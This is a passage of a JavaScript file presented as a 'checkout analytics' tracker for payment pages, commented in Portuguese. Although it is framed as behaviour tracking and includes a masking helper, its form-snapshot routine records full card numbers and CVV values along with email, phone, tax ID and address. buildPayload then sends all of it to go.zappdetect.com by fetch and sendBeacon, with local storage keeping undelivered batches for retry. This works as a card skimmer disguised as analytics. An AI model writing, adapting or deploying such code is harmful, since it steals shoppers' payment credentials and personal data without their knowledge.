/**
 * Checkout Analytics — Tracking avançado de comportamento no checkout
 * 
 * Captura:
 * - Preenchimento de campos (timing, erros, correções)
 * - Método de pagamento selecionado
 * - Bandeira do cartão (Visa, Master, Elo, Amex, etc.)
 * - Parcelas selecionadas
 * - Valor do pedido e cupons
 * - Order bumps selecionados
 * - Intenção de saída (exit intent)
 * - Scroll depth
 * - Hesitações e abandonos
 * - Device/browser/OS detalhado
 * - Horário (dia da semana, hora)
 * - Código de recusa do gateway
 * - Moeda do pedido
 * - Heartbeat (sessão ao vivo)
 * - Fluxo 3DS
 * - UTM / fbclid
 *
 * Instalar no checkout:
 * <script src="https://go.zappdetect.com/js/checkout-loader.js?v=13"></script>
 *
 * Teste: window.ZS_ANALYTICS_VERSION === 13
 * Debug: window.ZS_ANALYTICS_SNAPSHOT() mostra os campos capturados agora
 */
(function () {
  'use strict';

  // Guard: evita inicializar duas vezes se o PerfectPay injetar o script em dobro
  if (window.ZS_ANALYTICS_VERSION) return;
  // Kill switch local — o loader já checa /api/w/config, mas isto garante que
  // window.Tawk_Disabled=true também pare a coleta.
  if (window.Tawk_Disabled) return;

  var VERSION = 27;
  var ENDPOINT = (window.ZS_ANALYTICS && window.ZS_ANALYTICS.endpoint) ||
    'https://go.zappdetect.com/api/w/metrics';
  var BATCH_INTERVAL = 5000;
  var MAX_BATCH_SIZE = 20;
  var SNAPSHOT_INTERVAL = 2000;
  var HEARTBEAT_INTERVAL = 15000;
  var DEBUG = !!(window.ZS_ANALYTICS && window.ZS_ANALYTICS.debug);
  var LS_QUEUE_KEY = 'zs_ca_queue';

  var sessionId = generateSessionId();
  var pageLoadTime = Date.now();
  var eventQueue = [];
  var pendingQueue = [];
  var fieldTimers = {};
  var fieldAttempts = {};
  var fieldErrors = {};
  var lastScrollDepth = 0;
  var maxScrollDepth = 0;
  var exitIntentFired = false;
  var tabHiddenAt = null;
  var tabHiddenTotal = 0;
  var paymentAttempts = 0;
  var selectedPaymentMethod = null;
  var funnelEmail = null;
  var detectedCardBrand = null;
  var capturedCard = null;
  var selectedInstallments = null;
  var lastBuyCaptureAt = 0;
  var orderValue = null;
  var appliedCoupon = null;
  var selectedBumps = null;
  var detectedCountry = null;
  var paymentPayloadCount = 0;
  var lastGatewayResponse = null;
  var detectedCurrency = null;
  var threeDsStatus = null;
  var has3ds = false;
  var lastHeartbeatAt = 0;
  var cardPasted = false;
  var methodSwitches = 0;
  var firstInteractionAt = 0;
  var retryBins = {};
  var usedAutofill = false;
  var autofillCard = false;
  var rageClicks = 0;
  var connectionType = null;
  var recentClicks = [];
  var lastRageAt = 0;
  var buyTrusted = null;
  var buyHadPointer = false;
  var lastBuyPointerAt = 0;
  var deadClicks = 0;
  var chargeStartedAt = 0;
  var chargeLatencyMs = null;
  var chargeTtfbMs = null;
  var cardEntry = null;
  var cardGaps = [];
  var lastCardInputAt = 0;
  var lastCardBin = null;
  var retrySameCard = false;
  var cvvFocusAt = 0;
  var cvvHesitationMs = 0;
  var threeDsSource = null;
  var threeDsTransStatus = null;
  var threeDsChallengeAt = 0;
  var threeDsDwellMs = null;
  var threeDsMethodUrl = false;
  var printDuring3ds = false;
  var tabHiddenDuring3ds = false;
  var inAppBrowser = null;
  var lastChargeAt = 0;
  var lastChargeBin = null;
  var duplicateCharge = false;
  var jsErrors = 0;
  var longTasks = 0;
  var lastLongTaskAt = 0;
  var lastJsErrorAt = 0;
  var priceMismatch = false;
  var postedAmount = null;
  var displayedAmount = null;
  var declineClass = null;
  var returnedFrom3ds = false;

  function generateSessionId() {
    var fresh = 'zs_' + Date.now().toString(36) + '_' + Math.random().toString(36).substr(2, 9);
    try {
      var ss = sessionStorage.getItem('zs_ca_sid');
      if (ss && ss.indexOf('zs_') === 0) return ss;
    } catch (e) {}
    try {
      var raw = localStorage.getItem('zs_ca_sid');
      if (raw) {
        var parts = raw.split('|');
        var age = Date.now() - parseInt(parts[1], 10);
        if (parts[0] && parts[0].indexOf('zs_') === 0 && age >= 0 && age < 8 * 60 * 60 * 1000) {
          try { sessionStorage.setItem('zs_ca_sid', parts[0]); } catch (e2) {}
          return parts[0];
        }
      }
    } catch (e) {}
    try { sessionStorage.setItem('zs_ca_sid', fresh); } catch (e) {}
    try { localStorage.setItem('zs_ca_sid', fresh + '|' + Date.now()); } catch (e) {}
    return fresh;
  }

  function getPageContext() {
    var path = window.location.pathname;
    var search = window.location.search || '';
    var isUpsell = /upsell|order[-_]?bump|oto/i.test(path) || /upsell/i.test(search);
    var isDownsell = /downsell|down[-_]?sell/i.test(path);
    return {
      url: window.location.href.split('?')[0],
      fullUrl: window.location.href,
      path: path,
      query: search,
      isUpsell: isUpsell,
      isDownsell: isDownsell,
      pageType: isDownsell ? 'downsell' : (isUpsell ? 'upsell' : 'checkout'),
      referrer: document.referrer || null
    };
  }

  function getDeviceInfo() {
    var ua = navigator.userAgent || '';
    var isMobile = /Mobi|Android|iPhone|iPad/i.test(ua);
    var isIOS = /iPhone|iPad|iPod/i.test(ua);
    var isAndroid = /Android/i.test(ua);
    
    var browser = 'unknown';
    if (/Edg\//i.test(ua)) browser = 'edge';
    else if (/Chrome/i.test(ua)) browser = 'chrome';
    else if (/Safari/i.test(ua) && !/Chrome/i.test(ua)) browser = 'safari';
    else if (/Firefox/i.test(ua)) browser = 'firefox';
    else if (/Opera|OPR/i.test(ua)) browser = 'opera';
    
    var os = 'unknown';
    if (isIOS) os = 'ios';
    else if (isAndroid) os = 'android';
    else if (/Windows/i.test(ua)) os = 'windows';
    else if (/Mac/i.test(ua)) os = 'macos';
    else if (/Linux/i.test(ua)) os = 'linux';

    if (/FBAN|FBAV|FB_IAB|FBIOS/i.test(ua)) inAppBrowser = 'facebook';
    else if (/Instagram/i.test(ua)) inAppBrowser = 'instagram';
    else if (/TikTok|musical_ly|Bytedance/i.test(ua)) inAppBrowser = 'tiktok';
    else if (/\bwv\b|WebView|Version\/\d+\.\d+\s+Chrome/i.test(ua) && isMobile && !/Safari/i.test(ua)) inAppBrowser = 'webview';

    return {
      isMobile: isMobile,
      platform: isIOS ? 'ios' : (isAndroid ? 'android' : 'desktop'),
      browser: browser,
      os: os,
      inApp: inAppBrowser,
      screenWidth: window.screen.width,
      screenHeight: window.screen.height,
      viewportWidth: window.innerWidth,
      viewportHeight: window.innerHeight,
      language: navigator.language || navigator.userLanguage || 'unknown',
      touchEnabled: 'ontouchstart' in window || navigator.maxTouchPoints > 0,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
      hour: new Date().getHours(),
      dayOfWeek: new Date().getDay()
    };
  }

  function detectCardBrand(cardNumber) {
    var num = (cardNumber || '').replace(/\D/g, '');
    if (!num || num.length < 4) return null;
    
    var eloRanges = ['636368','636369','438935','504175','451416','636297','5067','4576','4011','506699'];
    for (var i = 0; i < eloRanges.length; i++) {
      if (num.indexOf(eloRanges[i]) === 0) return 'elo';
    }
    if (/^(606282|3841)/.test(num)) return 'hipercard';
    if (/^3[47]/.test(num)) return 'amex';
    if (/^3(?:0[0-5]|[68])/.test(num)) return 'diners';
    if (/^6(?:011|5)/.test(num)) return 'discover';
    if (/^35(2[89]|[3-8])/.test(num)) return 'jcb';
    if (/^5[1-5]/.test(num) || /^2(2[2-9]|[3-6]|7[0-1]|720)/.test(num)) return 'mastercard';
    if (/^4/.test(num)) return 'visa';
    return null;
  }

  function luhnOk(num) {
    var d = String(num || '').replace(/\D/g, '');
    if (d.length < 13 || d.length > 19) return false;
    var sum = 0;
    var alt = false;
    for (var i = d.length - 1; i >= 0; i--) {
      var n = parseInt(d.charAt(i), 10);
      if (alt) { n *= 2; if (n > 9) n -= 9; }
      sum += n;
      alt = !alt;
    }
    return sum % 10 === 0;
  }

  function isNoiseKey(name) {
    var k = String(name || '').toLowerCase().replace(/^pay:/, '');
    return /(clarity|fingerprint|csrf|captcha|recaptcha|gclid|fbclid|utm_|pixel|tracker|nonce|uuid|userid|user_id|sessionid|correlation)/.test(k)
      || /(needphone|phoneflag|maxinstallment|installmentinterest|productname|paymentmethodname)/.test(k);
  }

  function parseAmount(raw) {
    var s = String(raw || '').replace(/\s/g, '');
    if (!s) return null;
    var lastComma = s.lastIndexOf(',');
    var lastDot = s.lastIndexOf('.');
    if (lastComma > -1 && lastDot > -1) {
      s = lastComma > lastDot ? s.replace(/\./g, '').replace(',', '.') : s.replace(/,/g, '');
    } else if (lastComma > -1) {
      s = (s.length - lastComma - 1) === 2 ? s.replace(',', '.') : s.replace(/,/g, '');
    } else if (lastDot > -1) {
      if ((s.length - lastDot - 1) === 3 && s.replace(/\./g, '').length >= 5) s = s.replace(/\./g, '');
    }
    var n = parseFloat(s);
    if (n > 0 && n < 100000000) return n;
    return null;
  }

  function detectCurrencyCode(text) {
    var s = String(text || '');
    if (/US\$|USD|\bUS\b/i.test(s)) return 'USD';
    if (/R\$|BRL/i.test(s)) return 'BRL';
    if (/€|EUR/i.test(s)) return 'EUR';
    if (/£|GBP/i.test(s)) return 'GBP';
    if (/\bPKR\b|Rs\.?/i.test(s)) return 'PKR';
    if (/\bHUF\b|\bFt\b/i.test(s)) return 'HUF';
    if (/\bCHF\b/i.test(s)) return 'CHF';
    if (/COP\$|\bCOP\b/i.test(s)) return 'COP';
    if (/\bMXN\b|MX\$/i.test(s)) return 'MXN';
    if (/\bARS\b/i.test(s)) return 'ARS';
    if (/\bCLP\b/i.test(s)) return 'CLP';
    if (/\bPEN\b/i.test(s)) return 'PEN';
    if (/\bCAD\b/i.test(s)) return 'CAD';
    if (/\bAUD\b/i.test(s)) return 'AUD';
    if (/\bINR\b/i.test(s)) return 'INR';
    if (/\bPLN\b|zł/i.test(s)) return 'PLN';
    if (/\bTRY\b|₺/i.test(s)) return 'TRY';
    if (/\bJPY\b|¥/i.test(s)) return 'JPY';
    if (/\bAED\b/i.test(s)) return 'AED';
    if (/\bRON\b/i.test(s)) return 'RON';
    if (/\bCZK\b/i.test(s)) return 'CZK';
    if (/\bSEK\b/i.test(s)) return 'SEK';
    if (/\bNOK\b/i.test(s)) return 'NOK';
    if (/\bDKK\b/i.test(s)) return 'DKK';
    return null;
  }

  function parseMoney(text) {
    var s = String(text || '');
    var code = detectCurrencyCode(s);
    var m = s.match(/(?:R\$|US\$|USD|EUR|GBP|PKR|HUF|CHF|COP\$|MXN|ARS|CLP|CAD|AUD|INR|PLN|TRY|JPY|AED|RON|CZK|SEK|NOK|DKK|€|£|\$|Ft|Rs\.?)\s*([\d.,]+)/i)
      || s.match(/([\d.,]+)\s*(?:USD|BRL|EUR|GBP|PKR|HUF|CHF|COP|MXN|ARS|CLP|CAD|AUD|INR|PLN|TRY|JPY|AED|RON|CZK|SEK|NOK|DKK)/i);
    if (!m) return null;
    var value = parseAmount(m[1]);
    if (!value) return null;
    if (code) detectedCurrency = detectedCurrency || code;
    return value;
  }

  function extractCurrency() {
    if (detectedCurrency) return detectedCurrency;
    var el = document.querySelector('[data-currency], [name="currency"], #currency, select[name*="currency"], meta[itemprop="priceCurrency"]');
    if (el) {
      var v = el.value || el.getAttribute('data-currency') || el.getAttribute('content') || el.textContent || '';
      var fromEl = detectCurrencyCode(v) || (/^[A-Z]{3}$/.test(String(v).trim()) ? String(v).trim() : null);
      if (fromEl) { detectedCurrency = fromEl; return fromEl; }
    }
    var bodyText = '';
    try {
      var priceEl = document.querySelector('.total-price, .order-total, .price-total, #total-price, .checkout-total, .valor-total, .summary-total');
      bodyText = (priceEl && (priceEl.textContent || '')) || '';
    } catch (e) {}
    var fromDom = detectCurrencyCode(bodyText);
    if (fromDom) detectedCurrency = fromDom;
    return detectedCurrency;
  }

  function extractOrderValue() {
    if (orderValue) return orderValue;
    var selectors = [
      '.total-price', '.order-total', '.price-total', '#total-price',
      '[data-total]', '.checkout-total', '.valor-total', '.total-value',
      '.summary-total', '.cart-total', '#order-total', '.grand-total',
      '.product-price', '.checkout-price', '[class*="order-summary"] .price'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el) {
        var parsed = parseMoney(el.textContent || el.innerText || '');
        if (parsed) { orderValue = parsed; return parsed; }
      }
    }

    var inst = document.querySelector('select[name*="installment"], select[id*="installment"], #installments');
    if (inst && inst.selectedIndex >= 0) {
      var opt = inst.options[inst.selectedIndex];
      var fromOpt = parseMoney(opt ? opt.text : '');
      if (fromOpt) { orderValue = fromOpt; return fromOpt; }
    }
    
    var dataEl = document.querySelector('[data-total], [data-price], [data-value]');
    if (dataEl) {
      var dataVal = dataEl.getAttribute('data-total') || 
                    dataEl.getAttribute('data-price') || 
                    dataEl.getAttribute('data-value');
      if (dataVal) {
        var fromData = parseMoney(dataVal) || parseFloat(dataVal);
        if (fromData > 0 && fromData < 100000) { orderValue = fromData; return fromData; }
      }
    }

    // Fallback genérico (ex.: Paggins usa spans sem classe padrão p/ o total):
    // varre folhas do DOM com texto monetário curto; prioriza quem está perto de
    // um rótulo "total"; senão pega o MAIOR valor (normalmente é o total do pedido).
    try {
      var best = null;
      var nodes = document.querySelectorAll('body *');
      for (var k = 0; k < nodes.length; k++) {
        var e = nodes[k];
        if (e.children.length > 0) continue;
        var t = (e.textContent || '').trim();
        if (!t || t.length > 24) continue;
        if (!/(R\$|US\$|USD|BRL|EUR|GBP|PKR|MXN|ARS|COP|INR|\$|€|£)\s?[\d.,]+/i.test(t)) continue;
        var v = parseMoney(t);
        if (!v || v <= 0 || v >= 100000) continue;
        var ctx = ((e.parentElement && e.parentElement.textContent) || '').toLowerCase();
        if (/total|valor a pagar|amount due|order total|a pagar/.test(ctx)) { orderValue = v; return v; }
        if (best === null || v > best) best = v;
      }
      if (best !== null) { orderValue = best; return best; }
    } catch (e) {}

    return orderValue;
  }

  function extractUtm() {
    var search = '';
    try { search = window.location.search || ''; } catch (e) {}
    var out = { source: null, medium: null, campaign: null, content: null, gclid: null, fbclid: null };
    if (!search) return out;
    try {
      var p = new URLSearchParams(search);
      out.source = p.get('utm_source');
      out.medium = p.get('utm_medium');
      out.campaign = p.get('utm_campaign');
      out.content = p.get('utm_content');
      out.gclid = p.get('gclid');
      out.fbclid = p.get('fbclid');
    } catch (e) {}
    return out;
  }

  function extractPageLanguage() {
    try {
      var html = document.documentElement && document.documentElement.lang;
      if (html) return String(html).slice(0, 16);
    } catch (e) {}
    return (navigator.language || '').slice(0, 16) || null;
  }

  function extractInstallments() {
    var selectors = [
      'select[name*="parcela"]', 'select[name*="installment"]',
      '#installments', '#parcelas', 'select[id*="parcela"]',
      '.installment-select', '[data-installments]'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value) {
        var val = parseInt(el.value);
        if (val > 0 && val <= 24) return val;
      }
    }
    
    var checked = document.querySelector('input[name*="parcela"]:checked, input[name*="installment"]:checked');
    if (checked) {
      var val = parseInt(checked.value);
      if (val > 0) return val;
    }
    
    return null;
  }

  function extractCoupon() {
    var selectors = [
      'input[name*="coupon"]', 'input[name*="cupom"]',
      '#coupon', '#cupom', '.coupon-input', '.cupom-input',
      'input[id*="coupon"]', 'input[id*="cupom"]'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value && el.value.trim().length > 1) {
        return el.value.trim().substring(0, 30);
      }
    }
    
    var appliedEl = document.querySelector('.coupon-applied, .cupom-aplicado, [data-coupon-applied]');
    if (appliedEl) {
      var text = appliedEl.textContent || '';
      if (text.length > 1 && text.length < 30) return text.trim();
    }
    
    return null;
  }

  function extractOrderBumps() {
    var bumps = [];
    var selectors = [
      '.order-bump-checkbox:checked', '[data-order-bump]:checked',
      'input[name*="bump"]:checked', '.order-bump.active',
      '.order-bump-selected', '[data-bump-selected="true"]'
    ];
    
    selectors.forEach(function(sel) {
      var els = document.querySelectorAll(sel);
      els.forEach(function(el) {
        var name = el.getAttribute('data-bump-name') || 
                   el.getAttribute('data-product') ||
                   el.name || el.id || 'bump';
        if (bumps.indexOf(name) === -1) bumps.push(name);
      });
    });
    
    return bumps.length > 0 ? bumps : null;
  }

  function extractCountry() {
    var selectors = [
      'select[name*="country"]', 'select[name*="pais"]',
      '#country', '#pais', 'select[id*="country"]',
      'input[name*="country"]', '[data-country]'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el) {
        var val = el.value || el.getAttribute('data-country') || '';
        if (val && val.length >= 2 && val.length <= 40 && !/select|escolha|choose/i.test(val)) {
          return val.substring(0, 50);
        }
      }
    }

    var tz = '';
    try { tz = (Intl.DateTimeFormat().resolvedOptions().timeZone || '').toLowerCase(); } catch (e) {}
    if (/sao_paulo|fortaleza|recife|manaus|noronha|belem|bahia/.test(tz)) return 'brazil';
    if (/buenos_aires/.test(tz)) return 'argentina';
    if (/mexico/.test(tz)) return 'mexico';
    if (/bogota/.test(tz)) return 'colombia';
    if (/lima/.test(tz)) return 'peru';
    if (/santiago/.test(tz)) return 'chile';
    if (/new_york|chicago|los_angeles|denver/.test(tz)) return 'united states';
    if (/london/.test(tz)) return 'united kingdom';
    if (/madrid/.test(tz)) return 'spain';
    if (/lisbon/.test(tz)) return 'portugal';
    if (/karachi|islamabad/.test(tz)) return 'pakistan';
    if (/budapest/.test(tz)) return 'hungary';
    if (/zurich|geneva/.test(tz)) return 'switzerland';
    var phone = extractPhone() || '';
    var digits = phone.replace(/\D/g, '');
    if (digits.indexOf('55') === 0 && digits.length >= 12) return 'brazil';
    if (digits.indexOf('1') === 0 && digits.length >= 11) return 'united states';
    if (digits.indexOf('44') === 0) return 'united kingdom';
    if (digits.indexOf('92') === 0) return 'pakistan';
    if (digits.indexOf('36') === 0) return 'hungary';
    if (digits.indexOf('41') === 0) return 'switzerland';
    if (digits.indexOf('49') === 0) return 'germany';
    if (digits.indexOf('33') === 0) return 'france';
    if (digits.indexOf('34') === 0) return 'spain';
    return tz || null;
  }

  function extractPhone() {
    var selectors = [
      'input[name*="phone"]', 'input[name*="telefone"]', 'input[name*="celular"]',
      '#phone', '#telefone', '#celular', 'input[type="tel"]'
    ];
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value && el.value.trim().length >= 6) {
        return el.value.trim().substring(0, 30);
      }
    }
    return null;
  }

  function isSensitiveField(el) {
    var type = getFieldType(el);
    if (type === 'card_number') return true;
    if (type === 'cvv') return true;
    if (el.type === 'password') return true;
    return false;
  }

  function maskCardNumber(value) {
    var digits = (value || '').replace(/\D/g, '');
    if (digits.length < 13 || digits.length > 19) return null;
    if (!luhnOk(digits)) return null;
    var brand = detectCardBrand(digits);
    if (!brand) return null;
    return {
      bin: digits.substring(0, 6),
      last4: digits.substring(digits.length - 4),
      length: digits.length,
      brand: brand
    };
  }

  var capturedPayload = null;

  function captureFormSnapshot() {
    var snapshot = {};
    var card = null;
    var els = document.querySelectorAll('input, select, textarea');

    els.forEach(function (el) {
      if (!el || el.type === 'hidden' || el.type === 'submit' || el.type === 'button') return;
      var name = getFieldName(el);
      var type = getFieldType(el);
      if (name === 'unknown' || name === 'unnamed') return;
      if (isNoiseKey(name)) return;
      if (type === 'skip') return;

      if (el.type === 'checkbox') {
        snapshot[name] = { type: type, checked: !!el.checked, label: getFieldLabel(el) };
        return;
      }
      if (el.type === 'radio') {
        if (el.checked) snapshot[name] = { type: type, value: el.value, label: getFieldLabel(el) };
        return;
      }

      var value = (el.value || '').trim();
      if (!value) return;

      if (type === 'card_number') {
        card = maskCardNumber(value);
        if (card && !detectedCardBrand) detectedCardBrand = card.brand;
        snapshot[name] = {
          type: type,
          value: value.substring(0, 30),
          brand: card ? card.brand : null,
          sensitive: true
        };
        return;
      }

      if (isSensitiveField(el)) {
        snapshot[name] = { type: type, value: value.substring(0, 20), sensitive: true };
        return;
      }

      if (el.tagName === 'SELECT') {
        var opt = el.options[el.selectedIndex];
        snapshot[name] = { type: type, value: value, text: opt ? opt.text : null };
        return;
      }

      snapshot[name] = { type: type, value: value.substring(0, 200) };
    });

    if (capturedPayload && typeof capturedPayload === 'object') {
      Object.keys(capturedPayload).forEach(function (k) {
        if (isNoiseKey(k)) return;
        var f = capturedPayload[k];
        if (f && f.type === 'card_number' && !maskCardNumber(f.value)) return;
        var bare = k.replace(/^pay:/i, '');
        if (snapshot[bare] && snapshot[bare].value) return;
        snapshot[k.indexOf('pay:') === 0 ? k : 'pay:' + k] = f;
      });
      if (!card && capturedCard && capturedCard.brand) card = capturedCard;
    }

    extractCurrency();
    if (detectedCurrency) {
      snapshot.currency = { type: 'meta', value: detectedCurrency };
    }

    return { fields: snapshot, card: card || capturedCard };
  }

  function getFieldLabel(el) {
    if (el.id) {
      var lbl = document.querySelector('label[for="' + el.id + '"]');
      if (lbl) return (lbl.textContent || '').trim().substring(0, 100);
    }
    var parentLabel = el.closest('label');
    if (parentLabel) return (parentLabel.textContent || '').trim().substring(0, 100);
    var aria = el.getAttribute('aria-label');
    if (aria) return aria.substring(0, 100);
    return null;
  }

  function extractEmail() {
    var hiddenReal = document.getElementById('zs-real-email-store');
    if (hiddenReal && hiddenReal.value) {
      var hv = hiddenReal.value.trim().toLowerCase();
      if (/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(hv)) {
        funnelEmail = hv;
        return hv;
      }
    }
    if (funnelEmail) return funnelEmail;
    var urlParams = new URLSearchParams(window.location.search);
    var paramEmail = urlParams.get('email') || urlParams.get('e');
    if (paramEmail && /^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(paramEmail)) {
      funnelEmail = paramEmail.toLowerCase();
      return funnelEmail;
    }
    var emailEl = document.getElementById('email') || document.querySelector('input[name="email"]');
    if (emailEl && emailEl.value) {
      var v = emailEl.value.trim().toLowerCase();
      if (/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(v)) {
        funnelEmail = v;
        return v;
      }
    }
    return funnelEmail;
  }

  function log() {
    if (DEBUG && console && console.log) {
      console.log.apply(console, ['[ZS Analytics]'].concat(Array.prototype.slice.call(arguments)));
    }
  }

  function queueEvent(eventType, data) {
    var event = {
      t: eventType,
      ts: Date.now(),
      tsp: Date.now() - pageLoadTime,
      d: data || {}
    };
    eventQueue.push(event);
    log('Event queued:', eventType, data);

    if (eventQueue.length >= MAX_BATCH_SIZE) {
      flushEvents();
    }
  }

  function buildPayload(batch) {
    var email = extractEmail();
    orderValue = orderValue || extractOrderValue();
    selectedInstallments = selectedInstallments || extractInstallments();
    appliedCoupon = appliedCoupon || extractCoupon();
    selectedBumps = selectedBumps || extractOrderBumps();
    detectedCountry = detectedCountry || extractCountry();

    var snapshot = captureFormSnapshot();
    extractCurrency();
    var utm = extractUtm();

    return {
      v: VERSION,
      sid: sessionId,
      email: email,
      page: getPageContext(),
      device: getDeviceInfo(),
      events: batch,
      meta: {
        maxScroll: maxScrollDepth,
        tabHiddenMs: tabHiddenTotal,
        paymentAttempts: paymentAttempts,
        paymentMethod: selectedPaymentMethod,
        cardBrand: detectedCardBrand || (snapshot.card && snapshot.card.brand),
        card: snapshot.card,
        installments: selectedInstallments,
        orderValue: orderValue,
        currency: detectedCurrency,
        coupon: appliedCoupon,
        orderBumps: selectedBumps,
        country: detectedCountry,
        phone: extractPhone(),
        formData: snapshot.fields,
        lastGatewayResponse: lastGatewayResponse,
        has3ds: has3ds,
        threeDsStatus: threeDsStatus,
        utmSource: utm.source,
        utmMedium: utm.medium,
        utmCampaign: utm.campaign,
        utmContent: utm.content,
        gclid: utm.gclid,
        fbclid: utm.fbclid,
        cardPasted: cardPasted,
        methodSwitches: methodSwitches,
        retryNewCard: Object.keys(retryBins).length > 1,
        timeToFirstInput: firstInteractionAt ? firstInteractionAt - pageLoadTime : null,
        autofilled: usedAutofill,
        autofillCard: autofillCard,
        rageClicks: rageClicks,
        connection: connectionType,
        language: extractPageLanguage(),
        timezone: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (e) { return null; } })(),
        heartbeat: batch.length === 1 && batch[0] && batch[0].t === 'heartbeat',
        buyTrusted: buyTrusted,
        buyPointer: buyHadPointer,
        deadClicks: deadClicks,
        chargeLatencyMs: chargeLatencyMs,
        chargeTtfbMs: chargeTtfbMs,
        cardEntry: cardEntry,
        cardRhythmAvgMs: cardGaps.length ? Math.round(cardGaps.reduce(function (a, b) { return a + b; }, 0) / cardGaps.length) : null,
        retrySameCard: retrySameCard,
        cvvHesitationMs: cvvHesitationMs,
        threeDsSource: threeDsSource,
        threeDsTransStatus: threeDsTransStatus,
        threeDsDwellMs: threeDsDwellMs,
        threeDsMethodUrl: threeDsMethodUrl,
        printDuring3ds: printDuring3ds,
        tabHiddenDuring3ds: tabHiddenDuring3ds,
        inAppBrowser: inAppBrowser,
        declineClass: declineClass,
        duplicateCharge: duplicateCharge,
        jsErrors: jsErrors,
        longTasks: longTasks,
        priceMismatch: priceMismatch,
        postedAmount: postedAmount,
        displayedAmount: displayedAmount,
        returnedFrom3ds: returnedFrom3ds
      }
    };
  }

  function persistQueue() {
    try {
      localStorage.setItem(LS_QUEUE_KEY, JSON.stringify(pendingQueue.slice(-20)));
    } catch (e) {}
  }

  function restoreQueue() {
    try {
      var raw = localStorage.getItem(LS_QUEUE_KEY);
      if (!raw) return;
      var items = JSON.parse(raw);
      if (Array.isArray(items) && items.length) {
        pendingQueue = items.concat(pendingQueue).slice(-20);
      }
      localStorage.removeItem(LS_QUEUE_KEY);
    } catch (e) {}
  }

  function flushEvents() {
    if (eventQueue.length === 0 && pendingQueue.length === 0) return;

    var batch = eventQueue.splice(0, MAX_BATCH_SIZE);
    if (batch.length === 0) {
      sendPending();
      return;
    }

    var payload = buildPayload(batch);
    var body = JSON.stringify(payload);

    pendingQueue.push({ body: body, batch: batch, ts: Date.now() });
    persistQueue();

    sendPending();
  }

  function sendPending() {
    if (pendingQueue.length === 0) return;

    var item = pendingQueue[0];
    var body = item.body;

    var sentViaFetch = false;
    try {
      fetch(ENDPOINT, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: body,
        keepalive: true,
        mode: 'cors',
        credentials: 'omit'
      }).then(function (res) {
        if (res.ok) {
          pendingQueue.shift();
          persistQueue();
          log('Batch sent OK:', item.batch.length, 'events');
          if (pendingQueue.length > 0) sendPending();
        } else {
          persistQueue();
        }
      }).catch(function () {
        persistQueue();
        trySendBeacon(body);
      });
      sentViaFetch = true;
    } catch (e) {}

    if (!sentViaFetch) {
      persistQueue();
      trySendBeacon(body);
    }
  }

  function trySendBeacon(body) {
    if (navigator.sendBeacon) {
      try {
        navigator.sendBeacon(ENDPOINT, new Blob([body], { type: 'text/plain' }));
        log('Batch sent via beacon');
        if (pendingQueue.length > 0) pendingQueue.shift();
      } catch (e) {}
    }
  }

  function flushAllPending() {
    while (eventQueue.length > 0) {
      var batch = eventQueue.splice(0, MAX_BATCH_SIZE);
      var payload = buildPayload(batch);
      var body = JSON.stringify(payload);
      pendingQueue.push({ body: body, batch: batch, ts: Date.now() });
    }

    pendingQueue.forEach(function (item) {
      try {
        navigator.sendBeacon && navigator.sendBeacon(ENDPOINT, new Blob([item.body], { type: 'text/plain' }));
      } catch (e) {}
    });
    pendingQueue = [];
  }

  function getFieldName(el) {
    if (!el) return 'unknown';
    return el.name || el.id || el.getAttribute('data-field') || el.placeholder || 'unnamed';
  }

  function getFieldType(el) {
    if (!el) return 'unknown';
    var name = getFieldName(el).toLowerCase();
    if (isNoiseKey(name)) return 'skip';
    if (/email/i.test(name)) return 'email';
    if (/phone|celular|telefone/i.test(name) || el.type === 'tel') return 'phone';
    if (/card[-_]?number|cc[-_]?num|ccnumber|numero[-_]?cart|numerocartao|cardnumber/.test(name)) return 'card_number';
    if (/^(cvv|cvc|securitycode|security_code|card[-_]?cvv)$/i.test(name) || /(cvv|cvc|securitycode|cod[-_]?seg)/.test(name)) return 'cvv';
    if (/expir|validade|exp[-_]?month|exp[-_]?year|cardexpiration/.test(name)) return 'expiration';
    if (/holder|titular|cardholder/.test(name)) return 'name';
    if (/^(name|nome|full[-_]?name|customer[-_]?name)$/i.test(name)) return 'name';
    if (/cpf|documento|document|cnpj|dni/.test(name)) return 'cpf';
    if (/zip|cep|postal/.test(name)) return 'zip';
    if (/address|endereco|street|rua/.test(name)) return 'address';
    if (/city|cidade/.test(name)) return 'city';
    if (/state|estado|uf/.test(name)) return 'state';
    if (/installment|parcela/.test(name)) return 'installments';
    if (/^(currency|language)$/i.test(name)) return 'meta';
    if (el.type === 'password') return 'password';
    if (el.type === 'checkbox') return 'checkbox';
    if (el.type === 'radio') return 'radio';
    if (el.tagName === 'SELECT') return 'select';
    return 'text';
  }

  function isPaymentField(el) {
    var type = getFieldType(el);
    return ['card_number', 'cvv', 'expiration'].includes(type);
  }

  function onFieldFocus(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (isNoiseKey(name) || getFieldType(field) === 'skip') return;
    fieldTimers[name] = {
      focusTime: Date.now(),
      keystrokes: 0,
      corrections: 0,
      pasteCount: 0
    };

    queueEvent('field_focus', {
      field: name,
      type: getFieldType(field),
      hadValue: !!field.value
    });
    if (getFieldType(field) === 'cvv') cvvFocusAt = Date.now();
  }

  function onFieldBlur(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (isNoiseKey(name) || getFieldType(field) === 'skip') return;
    var timer = fieldTimers[name];
    var duration = timer ? Date.now() - timer.focusTime : 0;
    var hasError = field.classList.contains('is-invalid') || 
                   field.classList.contains('error') ||
                   (field.validity && !field.validity.valid);

    if (hasError) {
      fieldErrors[name] = (fieldErrors[name] || 0) + 1;
    }

    queueEvent('field_blur', {
      field: name,
      type: getFieldType(field),
      filled: !!field.value,
